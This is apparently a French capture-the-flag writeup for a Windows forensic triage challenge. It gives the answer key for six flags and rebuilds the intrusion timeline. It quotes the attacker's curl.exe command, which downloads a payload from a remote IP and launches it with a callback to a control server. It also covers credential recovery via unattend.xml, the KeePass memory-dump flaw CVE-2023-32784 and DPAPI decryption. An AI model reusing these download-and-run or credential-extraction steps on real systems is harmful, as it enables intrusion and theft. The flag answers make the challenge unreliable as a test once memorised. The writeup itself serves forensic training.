# poste07-triage (DFIRx01–DFIRx06) — writeup

**Réponses :**

| # | Réponse |
|---|---|
| DFIRx01 | `curl.exe_T1105` |
| DFIRx02 | `MiseAJourVLC_T1053.005` |
| DFIRx03 | `2026-10-18T16:11:00Z` |
| DFIRx04 | `objectifsecurite` |
| DFIRx05 | `adm.ent.b12:ent-lycee-adm1n-2026` |
| DFIRx06 | `b12_pwn3d_2026` |

**Catégorie :** DFIR / Windows
**Fichiers :** `WRITEUP.md` (détail complet), [solve.py](../poste07-triage/solve.py), `C/`

## Chronologie reconstituée

1. **DFIRx01 — téléchargement (T1105).** `ConsoleHost_history.txt` montre
   `curl.exe -s -A "Mozilla/5.0" -o C:\Users\Public\vlc-updater.exe
   http://198.51.100.23:8080/update.bin` puis `Start-Process ... -c
   http://203.0.113.47:8080`. `curl.exe` est un binaire Microsoft signé
   (LOLBin) ; le prefetch `CURL.EXE-669CD8D3.pf` confirme l'exécution.
2. **DFIRx02 — persistance (T1053.005).** Tâche `MiseAJourVLC` (XML UTF-16),
   `Author LYC-B12-07\eleve`, `LogonTrigger`, `LeastPrivilege`, commande
   `C:\Users\Public\vlc-updater.exe -c http://203.0.113.47:8080`.
3. **DFIRx03 — exfiltration du classeur.** `$IQ0XD06.xlsx` dans la corbeille :
   FILETIME de suppression à l'offset 0x10 = `0x01DD5F1B44610E70` =
   `2026-10-18T16:11:00Z` (le FILETIME est déjà en UTC ; en local cela donne
   18:11, d'où le piège).
4. **DFIRx04 — mot de passe.** `unattend.xml` contient
   `bwBiAGoAZQBjAHQAaQBmAHMAZQBjAHUAcgBpAHQAZQBQAGEAcwBzAHcAbwByAGQA`,
   soit `objectifsecuritePassword` en UTF-16LE. Le mot de passe réellement saisi
   est `objectifsecurite` (16 caractères) : c'est la seule valeur qui permet de
   déchiffrer le masterkey DPAPI de l'utilisateur (HMAC-SHA512 vérifié). Le
   suffixe `Password` est un piège.
5. **DFIRx05 — coffre KeePass.** `sauvegarde_b12.zip` → `Database.kdbx` +
   `KeePass.DMP`. CVE-2023-32784 : le dump contient les chaînes résiduelles
   `●…●X` donnant tous les caractères sauf le premier → suffixe
   `offrefortlycee`. Master password `coffrefortlycee` (premier `c` trouvé par
   force brute d'un caractère). Entrée `ENT - compte admin` :
   `adm.ent.b12` / `ent-lycee-adm1n-2026`.
6. **DFIRx06 — signature de l'attaquant.** Presse-papiers épinglé, blob
   DPAPI-NG (`LOCAL=user`, OID `1.3.6.1.4.1.311.74.1.8`) : à l'offset 0x2d un
   blob DPAPI classique (AES-256 + SHA-512) référence le masterkey
   `486a28e9-…`, déchiffré avec le mot de passe DFIRx04 → KEK ; à 0x170 la CEK
   emballée AES-256 (RFC 3394) ; nonce GCM à 0x1b6, chiffré à 0x1c5. Plaintext
   UTF-16LE : `b12_pwn3d_2026`.

## Leçons

- Le maillon faible est le poste utilisateur : LOLBin signé, tâche planifiée,
  corbeille et presse-papiers oubliés.
- Les horodatages : toujours distinguer FILETIME UTC et affichage local.
- `unattend.xml` peut contenir un mot de passe en base64/UTF-16LE — mais le
  suffixe `Password` de la valeur n'est pas toujours saisi.
- Un dump KeePass reste exploitable (CVE-2023-32784) même sans le mot de passe
  complet ; le presse-papiers Windows chiffré n'est pas hors de portée une fois
  le masterkey utilisateur obtenu.

## Vérification

`python3 solve.py` rejoue l'extraction et les décodages ; les six réponses
ci-dessus sont celles validées sur la plateforme.
